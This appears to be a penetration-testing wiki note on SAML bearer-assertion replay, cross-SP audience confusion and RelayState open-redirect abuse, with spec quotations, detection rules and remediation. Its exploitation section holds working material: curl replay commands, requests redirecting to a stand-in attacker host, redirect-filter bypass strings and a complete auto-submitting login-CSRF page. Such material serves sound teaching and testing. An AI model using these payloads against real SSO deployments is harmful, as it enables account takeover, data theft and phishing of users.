# SAML Replay and RelayState Abuse

A SAML assertion can be perfectly signed and still be worthless as an authentication decision, because the signature says who issued it — not who it was for, when it expired, or whether it has already been spent.

> [!warning] Authorized use only
> Replaying assertions, forcing IdP-initiated logins into a victim's browser and chaining `RelayState` open redirects are live attacks against production authentication. Test only with written authorization covering both the service provider *and* the identity provider, which is usually a separate party. Demonstrate redirect and login-CSRF findings with a benign, clearly attributed destination — never a credential-harvesting page, even in a lab.

## Overview

A bearer assertion is a bearer credential: whoever holds it can present it. That design is fine as long as the service provider enforces the four constraints the SAML 2.0 profile puts around it — **who it was addressed to** (`Audience`), **where it was to be delivered** (`Recipient`), **how long it is good for** (`NotOnOrAfter`), and **that it has not been used already** (one-time use). Miss any one and a valid assertion becomes a reusable password.

This note covers the failures that do not touch the signature at all:

- **Replay** — presenting the same assertion twice, or after its window, because the SP keeps no cache of spent IDs.
- **Audience and recipient confusion** — an assertion minted for `sp-a` accepted by `sp-b`, because both trust the same IdP and neither checks it was named.
- **IdP-initiated acceptance** — an SP that accepts unsolicited responses has no `InResponseTo` to correlate against, which is what makes both of the above practical from a browser.
- **`RelayState` abuse** — the round-trip state parameter, in practice a raw URL, used as an open redirect and as the delivery vehicle for login CSRF.

The distinction from [[SAML-Signature-Wrapping]] matters when you write the report: there the finding is "your library resolves the wrong node"; here it is "your library is fine, your validation policy is missing".

---

## How It Works

### What the profile requires, verbatim

*Profiles for the OASIS Security Assertion Markup Language (SAML) V2.0* (OASIS Standard, 15 March 2005 — `saml-profiles-2.0-os`) §4.1.4.3 lists what the SP owes on every Web Browser SSO response:

> Regardless of the SAML binding used, the service provider MUST do the following:
> - Verify any signatures present on the assertion(s) or the response
> - Verify that the `Recipient` attribute in any bearer `<SubjectConfirmationData>` matches the assertion consumer service URL to which the `<Response>` or artifact was delivered
> - Verify that the `NotOnOrAfter` attribute in any bearer `<SubjectConfirmationData>` has not passed, subject to allowable clock skew between the providers
> - Verify that the `InResponseTo` attribute in the bearer `<SubjectConfirmationData>` equals the ID of its original `<AuthnRequest>` message, unless the response is unsolicited (see Section 4.1.5), in which case the attribute MUST NOT be present
> - Verify that any assertions relied upon are valid in other respects

§4.1.4.5 adds the anti-replay requirement for the binding that browsers actually use:

> If the HTTP POST binding is used to deliver the `<Response>`, the enclosed assertion(s) MUST be signed. The service provider MUST ensure that bearer assertions are not replayed, by maintaining the set of used ID values for the length of time for which the assertion would be considered valid based on the `NotOnOrAfter` attribute in the `<SubjectConfirmationData>`.

And §4.1.4.2 requires the IdP to *populate* those fields:

> The bearer `<SubjectConfirmation>` element described above MUST contain a `<SubjectConfirmationData>` element that contains a `Recipient` attribute containing the service provider's assertion consumer service URL and a `NotOnOrAfter` attribute that limits the window during which the assertion can be delivered. […] If the containing message is in response to an `<AuthnRequest>`, then the `InResponseTo` attribute MUST match the request's ID.

`saml-core-2.0-os` §2.5.1.4 defines the audience constraint — "The `<AudienceRestriction>` element specifies that the assertion is addressed to one or more specific audiences identified by `<Audience>` elements" — and is candid that it is advisory unless enforced: "a SAML relying party that is outside the audiences specified is capable of drawing conclusions from an assertion, [but] the SAML asserting party explicitly makes no representation as to accuracy or trustworthiness to such a party."

§2.5.1.5 defines `<OneTimeUse>` and spells out the cache the SP is meant to keep: "To support the single use constraint, a relying party should maintain a cache of the assertions it has processed containing such a condition."

Here is the whole constraint set in one assertion, annotated:

```xml
<saml:Assertion ID="_asrt001" Version="2.0" IssueInstant="2026-08-20T09:14:02Z"
                xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">
  <saml:Issuer>https://idp.corp.example/metadata</saml:Issuer>
  <saml:Subject>
    <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">alice@corp.example</saml:NameID>
    <saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
      <saml:SubjectConfirmationData
          InResponseTo="_req001"                               <!-- ties it to YOUR AuthnRequest -->
          Recipient="https://sp-a.corp.example/acs"             <!-- ties it to YOUR ACS URL -->
          NotOnOrAfter="2026-08-20T09:19:02Z"/>                 <!-- delivery window -->
    </saml:SubjectConfirmation>
  </saml:Subject>
  <saml:Conditions NotBefore="2026-08-20T09:13:32Z"
                   NotOnOrAfter="2026-08-20T09:19:02Z">         <!-- assertion validity window -->
    <saml:AudienceRestriction>
      <saml:Audience>https://sp-a.corp.example/metadata</saml:Audience>   <!-- ties it to YOU -->
    </saml:AudienceRestriction>
  </saml:Conditions>
  <saml:AuthnStatement AuthnInstant="2026-08-20T09:14:00Z"
                       SessionIndex="_sess001"
                       SessionNotOnOrAfter="2026-08-20T17:14:00Z">
    <saml:AuthnContext>
      <saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:PasswordProtectedTransport</saml:AuthnContextClassRef>
    </saml:AuthnContext>
  </saml:AuthnStatement>
</saml:Assertion>
```

Each of those five constraints is optional in the schema and enforced by application code. Anything the SP skips, you inherit.

### Why IdP-initiated flow is the weak one

```text
SP-initiated  — the SP has an anchor
  Browser              SP (sp-a)                       IdP
    │ GET /app  ────────►│
    │                    │ generate AuthnRequest ID=_req001, remember it
    │◄── 302 SAMLRequest=..&RelayState=/reports ────────┤
    │ ─────────────── GET /sso?SAMLRequest=..  ────────►│
    │ ◄──── auto-POST form: SAMLResponse (InResponseTo="_req001") ──┤
    │ POST /acs ────────►│ compare InResponseTo against _req001  ✔
    │◄── session ────────┤

IdP-initiated (unsolicited) — no anchor exists
  Browser              IdP                              SP (sp-a)
    │ login at portal ──►│
    │◄── auto-POST form: SAMLResponse (NO InResponseTo) ┤
    │ ───────────────── POST /acs ─────────────────────►│  nothing to compare against
    │◄──────────────── session ─────────────────────────┤
```

§4.1.5 makes the absence explicit: "An unsolicited `<Response>` MUST NOT contain an `InResponseTo` attribute, nor should any bearer `<SubjectConfirmationData>` elements contain one."

That single sentence removes the strongest anti-replay and anti-CSRF control in the protocol. Everything else — `Recipient`, `Audience`, the validity window, the spent-ID cache — has to carry the load alone. An SP that supports IdP-initiated login and skips any of them is exploitable from an attacker's web page.

### RelayState — an open redirect the specification sanctioned

`saml-bindings-2.0-os` says the same thing in §3.4.3 (HTTP Redirect) and §3.5.3 (HTTP POST):

> `RelayState` data MAY be included with a SAML protocol message transmitted with this binding. The value MUST NOT exceed 80 bytes in length and SHOULD be integrity protected by the entity creating the message independent of any other protections that may or may not exist during message transmission. Signing is not realistic given the space limitation, but because the value is exposed to third-party tampering, the entity SHOULD ensure that the value has not been tampered with by using a checksum, a pseudo-random value, or similar means.

"Exposed to third-party tampering" is the specification telling you, in 2005, that `RelayState` is attacker-controlled. And §3.1.1 requires the responder to echo it back unchanged: "it MUST place the exact `RelayState` data it received with the request into the corresponding `RelayState` parameter in the response."

Then §4.1.5 of the profiles document licenses the dangerous usage outright:

> Of special mention is that the identity provider MAY include a binding-specific "RelayState" parameter that indicates, based on mutual agreement with the service provider, how to handle subsequent interactions with the user agent. **This MAY be the URL of a resource at the service provider.**

Implementers read "MAY be the URL of a resource at the service provider" and shipped `redirect(params[:RelayState])`. The 80-byte ceiling is the tell: a conformant deployment uses an opaque handle, so a `RelayState` longer than 80 bytes — or one that looks like a URL at all — is a strong signal the SP is redirecting to it raw.

This is the browser-exploitation half of a problem the API course covers from the authorization-server side; for the OAuth analogue see [[OAuth-Redirect-URI-Attacks]] and, for the underlying primitive, [[Unvalidated-Redirects-and-Forwards]].

---

## Finding It

Decode and inventory every constraint. What is *absent* matters as much as what is present:

```bash
echo "$SAMLRESPONSE" | base64 -d | xmllint --format - > original.xml

xmlstarlet sel -t \
  -o "InResponseTo(resp) : " -v "//*[local-name()='Response']/@InResponseTo"      -n \
  -o "Destination        : " -v "//*[local-name()='Response']/@Destination"       -n \
  -o "Assertion ID       : " -v "//*[local-name()='Assertion']/@ID"               -n \
  -o "Recipient          : " -v "//*[local-name()='SubjectConfirmationData']/@Recipient" -n \
  -o "SCD InResponseTo   : " -v "//*[local-name()='SubjectConfirmationData']/@InResponseTo" -n \
  -o "SCD NotOnOrAfter   : " -v "//*[local-name()='SubjectConfirmationData']/@NotOnOrAfter" -n \
  -o "Cond NotBefore     : " -v "//*[local-name()='Conditions']/@NotBefore"       -n \
  -o "Cond NotOnOrAfter  : " -v "//*[local-name()='Conditions']/@NotOnOrAfter"    -n \
  -o "Audience           : " -v "//*[local-name()='Audience']"                    -n \
  -o "OneTimeUse present : " -v "count(//*[local-name()='OneTimeUse'])"           -n \
  original.xml
```

Then run the matrix. Each row is an independent finding:

| Test | Method | Vulnerable if |
| --- | --- | --- |
| Simple replay | Submit the identical `SAMLResponse` a second time | A second session is issued |
| Late replay | Wait past `NotOnOrAfter`, then submit | Session issued outside the window |
| Recipient mismatch | Edit `Recipient` to another URL; submit to the real ACS | Accepted (it is checked against the wrong thing, or not at all) |
| Audience mismatch | Take an `sp-a` assertion, POST it to `sp-b`'s ACS | `sp-b` issues a session |
| `InResponseTo` forgery | Set a random `InResponseTo` on an SP-initiated response | Accepted |
| Unsolicited acceptance | Strip `InResponseTo` entirely, POST cold | Accepted at an SP-initiated-only deployment |
| Destination mismatch | Change `Destination` on the Response | Accepted |
| `RelayState` redirect | Set `RelayState=https://attacker.example/` | Final `Location` is off-site |
| `RelayState` length | Measure the legitimate value | Longer than 80 bytes, or parses as a URL |

> [!note] Editing `Recipient`, `Audience` or timestamps invalidates the signature
> Those attributes are inside the signed assertion. Changing them is only meaningful against an SP that fails signature checking — test that separately via [[SAML-Signature-Exclusion-and-Comment-Injection]]. The genuinely dangerous replay tests are the ones that change **nothing**: submit the untouched assertion twice, late, or to a different service provider.

Baseline first: re-encode the unmodified message and confirm it is accepted, or every negative result below is an encoding artefact.

---

## Exploitation

### Cross-SP replay (audience confusion)

The highest-value replay needs no editing whatsoever. In an enterprise estate a dozen SPs trust the same IdP. Log in to a low-value one you are entitled to use — a wiki, a status page — capture the `SAMLResponse` in Burp, and POST it verbatim to a high-value SP's ACS endpoint:

```http
POST /acs HTTP/1.1
Host: sp-b.corp.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 4102
Origin: https://idp.corp.example
Referer: https://idp.corp.example/sso

SAMLResponse=PHNhbWxwOlJlc3BvbnNlIHhtbG5zOnNhbWxwPSJ1cm46b2FzaXM...&RelayState=%2Fdashboard
```

```http
HTTP/1.1 302 Found
Location: https://sp-b.corp.example/dashboard
Set-Cookie: SPBSESSION=6d2f91ac4b7e0338; Path=/; Secure; HttpOnly; SameSite=Lax
Content-Length: 0
```

The assertion says `<saml:Audience>https://sp-a.corp.example/metadata</saml:Audience>` and `Recipient="https://sp-a.corp.example/acs"`. `sp-b` issued a session anyway. That is the finding, and it is worth exactly as much as the most privileged SP in the federation that fails the check.

### Simple and late replay

```bash
# Capture once, replay twice
curl -sk -o /dev/null -w '%{http_code} %{redirect_url}\n' \
  -X POST https://sp.corp.example/acs \
  --data-urlencode "SAMLResponse=$SAMLRESPONSE" --data-urlencode "RelayState=/dashboard"

curl -sk -o /dev/null -w '%{http_code} %{redirect_url}\n' \
  -X POST https://sp.corp.example/acs \
  --data-urlencode "SAMLResponse=$SAMLRESPONSE" --data-urlencode "RelayState=/dashboard"
```

Two `302`s with two distinct session cookies means the spent-ID cache required by §4.1.4.5 does not exist. Repeat after the `NotOnOrAfter` instant has passed to test the validity window independently — some SPs implement the cache but apply a clock-skew allowance measured in hours rather than minutes, which is a finding of its own.

### RelayState as an open redirect

```http
POST /acs HTTP/1.1
Host: sp.corp.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 4188

SAMLResponse=PHNhbWxwOlJlc3BvbnNlIHhtbG5zOnNhbWxwPSJ1cm46b2FzaXM...&RelayState=https%3A%2F%2Fattacker.example%2Fsso-complete
```

```http
HTTP/1.1 302 Found
Location: https://attacker.example/sso-complete
Set-Cookie: SPSESSION=1a9c73be55f0e42d; Path=/; Secure; HttpOnly; SameSite=Lax
Content-Length: 0
```

If the SP filters absolute URLs, work the usual open-redirect bypass set — scheme-relative `//attacker.example`, backslash variants `/\attacker.example`, userinfo `https://sp.corp.example@attacker.example/`, and encoded traversal. Those payloads and their browser-by-browser behaviour live in [[Open-Redirect-Payload]] and [[Unvalidated-Redirects-and-Forwards]]; do not re-derive them here.

What makes this variant unusually convincing as a phish is the journey: the victim starts on the genuine SP, authenticates against the **genuine IdP** with the real domain in the address bar, completes real MFA, and only then lands on the attacker's page. Every trust signal a user is taught to check was satisfied.

### RelayState plus IdP-initiated flow as login CSRF

If the SP accepts unsolicited responses, an attacker can push **their own** valid assertion into a victim's browser and silently log the victim into the attacker's account. Anything the victim then enters — a document upload, a payment method, an API key — lands in an account the attacker controls.

Complete attacker page:

```html
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>Loading your report…</title>
  <style>
    body { font: 16px/1.5 system-ui, sans-serif; margin: 4rem auto; max-width: 32rem; color: #333; }
    .spinner { width: 2rem; height: 2rem; border: 3px solid #ddd; border-top-color: #666;
               border-radius: 50%; animation: spin 0.8s linear infinite; margin: 2rem auto; }
    @keyframes spin { to { transform: rotate(360deg); } }
  </style>
</head>
<body>
  <h1>Loading your report…</h1>
  <div class="spinner" role="status" aria-label="Loading"></div>
  <p>You will be redirected automatically.</p>

  <!-- Assertion below was legitimately issued by the IdP for the ATTACKER's own account,
       captured from an IdP-initiated login. Nothing in it is forged. -->
  <form id="sso" method="POST" action="https://sp.corp.example/acs">
    <input type="hidden" name="SAMLResponse"
           value="PHNhbWxwOlJlc3BvbnNlIHhtbG5zOnNhbWxwPSJ1cm46b2FzaXM6bmFtZXM6dGM6U0FNTDoyLjA6cHJvdG9jb2wiIElEPSJfcmVzcDAwMSIgVmVyc2lvbj0iMi4wIj4uLi48L3NhbWxwOlJlc3BvbnNlPg==">
    <input type="hidden" name="RelayState" value="/documents/upload">
  </form>

  <script>
    document.getElementById('sso').submit();
  </script>
  <noscript>
    <button type="submit" form="sso">Continue</button>
  </noscript>
</body>
</html>
```

Two details decide whether this works in a modern browser:

- **`SameSite` does not stop it.** MDN is explicit that `SameSite` "controls whether or not a cookie is sent with cross-site requests" — it governs *sending*, not *setting*. This flow needs no existing cookie to be sent; the cross-site POST to `/acs` is a top-level navigation, and the SP's `Set-Cookie` on the response establishes a brand-new session. The subsequent navigation to `RelayState` is same-site, so the fresh `SameSite=Lax` cookie rides along normally.
- **`RelayState` steers the landing page.** Pointing it at the SP's upload, billing or API-key page puts the victim exactly where their input becomes the attacker's data — a plain redirect to `/dashboard` is far less useful. Because the SP echoes `RelayState` back unmodified (§3.1.1), the attacker controls the destination without touching the signed assertion.

Defences that actually break this are covered under Remediation: disable IdP-initiated login, or require a signed, session-bound `RelayState` handle the SP itself issued.

### Forcing IdP-initiated at an SP-initiated deployment

Many SPs are configured for SP-initiated flow only, but the code path for unsolicited responses is still compiled in. Strip the `InResponseTo` attributes — from both the `<samlp:Response>` and every `<saml:SubjectConfirmationData>`, exactly as §4.1.5 requires of a genuinely unsolicited message — and POST cold with no prior `AuthnRequest`:

```bash
xmlstarlet ed \
  -d "//*[local-name()='Response']/@InResponseTo" \
  -d "//*[local-name()='SubjectConfirmationData']/@InResponseTo" \
  original.xml > unsolicited.xml
base64 -w0 unsolicited.xml
```

Note that these attributes sit inside the signed assertion, so a successful result here also proves a signature-validation failure — cross-check against [[SAML-Signature-Exclusion-and-Comment-Injection]] before writing it up as a pure replay issue. The clean version of this test is to obtain a genuinely unsolicited response from the IdP's portal and replay *that*.

### Golden SAML — the boundary of this note

If an attacker steals the IdP's token-signing private key, they mint arbitrary assertions for arbitrary users at arbitrary SPs, and every control described above is irrelevant. MITRE ATT&CK catalogues this as **T1606.002 — Forge Web Credentials: SAML Tokens**, a sub-technique of T1606, noting that an adversary may forge SAML tokens if they possess "a valid SAML token-signing certificate", which can grant administrative privileges and bypass multi-factor authentication.

This is a post-compromise identity-infrastructure attack, not a web-application finding: it requires prior access to the IdP host or its key store. Mention it in a report as the consequence of IdP key exposure; do not attempt it in a web application assessment.

---

## Impact

| Dimension | Effect |
| --- | --- |
| Cross-SP replay | Lateral movement across the federation — one low-value SP login becomes access to every SP that skips `Audience`/`Recipient` checks |
| Simple replay | A captured assertion becomes a reusable credential for the life of the validity window, or indefinitely where none is enforced |
| Login CSRF via IdP-initiated flow | Victim's data, uploads, payment details and API keys deposited into an attacker-controlled account |
| `RelayState` open redirect | High-credibility phishing — the victim authenticates against the genuine IdP with genuine MFA before landing on attacker infrastructure |
| Session fixation risk | Where the SP reuses a pre-authentication session identifier across the ACS POST, the attacker's known identifier becomes the victim's authenticated session |
| Detectability | Low — every request is a well-formed, correctly signed SAML message; only correlation across SPs or across time reveals it |
| Prerequisites | Replay needs one captured assertion; cross-SP replay needs one valid account anywhere in the federation; login CSRF needs the victim to load one page |
| Typical severity | High to Critical for cross-SP replay and login CSRF; Medium for `RelayState` open redirect alone, rising when chained |

---

## Detection

- **Alert on any assertion `ID` seen twice.** The spent-ID cache mandated by `saml-profiles-2.0-os` §4.1.4.5 already holds this data at a conformant SP; wire a duplicate hit to an alert instead of a silent rejection.
- **Alert on the same assertion `ID` presented to two different service providers.** This is the cross-SP replay signature and needs central correlation of SP logs, not per-SP rules.
- **Alert on `Audience` or `Recipient` values that do not match the receiving SP.** Log the mismatch even when you reject it — a burst means someone is walking your federation.
- **Alert on unsolicited responses at SPs configured for SP-initiated flow only**, and on any response whose `InResponseTo` matches no `AuthnRequest` your SP issued in the last few minutes.
- **Alert on `RelayState` values that are absolute URLs, exceed 80 bytes, or contain `//`, `\`, `@` or `%2F%2F`.** All four are either spec violations or bypass attempts; a conformant deployment uses a short opaque handle.
- **Alert on post-authentication redirects leaving the SP's own origin.** The `Location` header after a successful ACS POST should never be off-site.
- **Alert on assertions accepted with a delivery timestamp outside a tight skew allowance.** If your SP tolerates hours of skew, that tolerance is the replay window — measure it and alarm on the tail.
- **Watch for a single `NameID` establishing sessions at an implausible number of SPs within seconds**, which distinguishes assertion sharing from ordinary SSO fan-out.
- **Track `SessionIndex` reuse.** The same `SessionIndex` appearing under two different browser fingerprints or source networks indicates a shared, replayed assertion.

---

## Remediation

- **Maintain the spent-assertion cache.** Store every accepted assertion `ID` until its `NotOnOrAfter` has passed, and reject repeats — this is a MUST in `saml-profiles-2.0-os` §4.1.4.5, not an optimisation.
- **Enforce `Audience` against your own entity ID** on every assertion. Reject rather than log-and-continue. This single check kills cross-SP replay.
- **Enforce `Recipient` against the exact ACS URL the message arrived at**, and `Destination` on the `<samlp:Response>` likewise.
- **Enforce `InResponseTo`** against a server-side record of `AuthnRequest` IDs you issued, delete the record on use, and expire it on a short timer.
- **Disable IdP-initiated (unsolicited) login unless a business requirement demands it.** It is the control that makes the rest of this note exploitable from a web page. Where it must stay, compensate with strict `Audience`, `Recipient`, one-time-use and a hard `RelayState` allow-list.
- **Keep the validity window short and the clock skew tight.** Five minutes of assertion lifetime and sixty seconds of skew are workable; hours are a replay window with a nice name. Run NTP on both sides.
- **Treat `RelayState` as an opaque server-issued handle.** The SP generates a random token, stores the intended destination server-side against the user's pre-authentication session, and puts only the token on the wire. Never `redirect(RelayState)`.
- **If a URL must travel in `RelayState`, allow-list it as a path.** Require a leading `/` followed by an alphanumeric character, reject `//`, `\`, `@`, `:` and any encoded form of them, and resolve against your own origin before redirecting.
- **Honour the 80-byte limit** from `saml-bindings-2.0-os` §3.4.3 / §3.5.3 and the integrity advice in the same sections — a checksum or pseudo-random value, as the specification recommends.
- **Rotate the session identifier at the ACS endpoint.** Issue a fresh session ID after the assertion is accepted so a pre-authentication identifier known to an attacker cannot be promoted — see [[Session-Management/Session-Management|Session Management]].
- **Protect the IdP's token-signing key** with an HSM or equivalent, monitor its use, and rotate on any suspicion; this is what stands between you and MITRE ATT&CK T1606.002.

---

## References

- OASIS, *Profiles for the OASIS Security Assertion Markup Language (SAML) V2.0*, OASIS Standard, 15 March 2005 — `saml-profiles-2.0-os`, §4.1.4.2 Response usage, §4.1.4.3 Response message processing rules, §4.1.4.5 POST-specific processing rules, §4.1.5 Unsolicited responses. <http://docs.oasis-open.org/security/saml/v2.0/saml-profiles-2.0-os.pdf>
- OASIS, *Bindings for the OASIS Security Assertion Markup Language (SAML) V2.0*, OASIS Standard, 15 March 2005 — `saml-bindings-2.0-os`, §3.1.1 Use of RelayState, §3.4.3 and §3.5.3 RelayState, §3.4.4.1 DEFLATE Encoding. <http://docs.oasis-open.org/security/saml/v2.0/saml-bindings-2.0-os.pdf>
- OASIS, *Assertions and Protocols for the OASIS Security Assertion Markup Language (SAML) V2.0*, OASIS Standard, 15 March 2005 — `saml-core-2.0-os`, §2.4.1.2 `<SubjectConfirmationData>`, §2.5.1.2 `NotBefore`/`NotOnOrAfter`, §2.5.1.4 `<AudienceRestriction>`, §2.5.1.5 `<OneTimeUse>`. <http://docs.oasis-open.org/security/saml/v2.0/saml-core-2.0-os.pdf>
- MDN Web Docs, *Set-Cookie* — the `SameSite` attribute controls whether a cookie is **sent** with cross-site requests; `Lax` excludes POST for sending, and does not restrict cookie setting. <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie>
- MITRE ATT&CK, *T1606.002 — Forge Web Credentials: SAML Tokens*, sub-technique of T1606. <https://attack.mitre.org/techniques/T1606/002/>
- RFC 1951, *DEFLATE Compressed Data Format Specification version 1.3* — the compression referenced by the HTTP-Redirect binding. <https://www.rfc-editor.org/rfc/rfc1951>

---

## Related

- [[SAML-Signature-Wrapping]] — when the signature *is* required and *is* checked, but resolved against the wrong element.
- [[SAML-Signature-Exclusion-and-Comment-Injection]] — the checks to run first, since a missing signature makes every constraint here editable.
- [[SSO-Testing-Tooling]] — capturing, replaying and diffing assertions across service providers in Burp, and standing up a test IdP for unsolicited-response experiments.
- [[OAuth-State-CSRF-and-Account-Linking]] — the OAuth equivalent of login CSRF, where a missing `state` plays the role IdP-initiated flow plays here.
- [[OAuth-Redirect-URI-Attacks]] — the same open-redirect primitive in the OAuth callback, from the browser side.
- [[Unvalidated-Redirects-and-Forwards]] — the underlying redirect vulnerability class and its filter bypasses.
- [[Open-Redirect-Payload]] — the payload set to work through when `RelayState` is partially filtered.
- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — the general form of the auto-submitting cross-origin POST used above.
- [[Session-Management/Session-Management|Session Management]] — session fixation and identifier rotation at the assertion consumer endpoint.
- [[OAuth-SAML-and-SSO-Attacks]] — the federated-identity hub that frames where this note sits.
